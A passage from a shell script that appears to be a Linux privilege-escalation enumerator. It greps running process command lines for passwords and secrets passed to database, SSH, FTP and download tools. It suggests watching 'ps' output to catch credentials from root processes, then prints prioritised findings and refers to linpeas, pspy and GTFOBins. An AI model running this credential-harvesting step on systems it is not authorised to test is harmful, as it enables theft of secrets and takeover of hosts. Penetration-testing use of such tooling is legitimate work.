ps auxww 2>/dev/null | grep -iE "password=|passwd=|pwd=|PGPASSWORD|MYSQL_PWD|sshpass|--password|-pass |secret=|(mysql|mysqladmin|psql|smbclient|mongo|redis-cli|curl|wget|ftp) +-p[A-Za-z0-9]" | grep -vE "grep|lin-privesc|\[[^]]*\]" | head -6 | while read pl; do vuln MED "credential in process cmdline" "$(echo "$pl"|cut -c1-160)" "watch -n1 'ps auxww|grep -i pass'  # catch scheduled/root procs passing creds"; done
info "hunt root cron/procs with pspy64 (serve from Kali SharePoint)"

# ------------------------------------------------------------ summary
sec "PRIORITISED FINDINGS"
echo -e "$FINDINGS" | grep -v "^$" | sort -t'|' -k1 | while IFS='|' read sev title exp; do
  col=$C; case $sev in CRIT|HIGH) col=$R;; MED) col=$Y;; esac
  echo -e "  ${col}[$sev] $title${E}"; [ -n "$exp" ] && echo -e "        ${G}-> $exp${E}"
done
echo -e "${G}[+] done. Cross-check with linpeas (serve from Kali SharePoint/linux). GTFOBins for every SUID/sudo/cap.${E}"
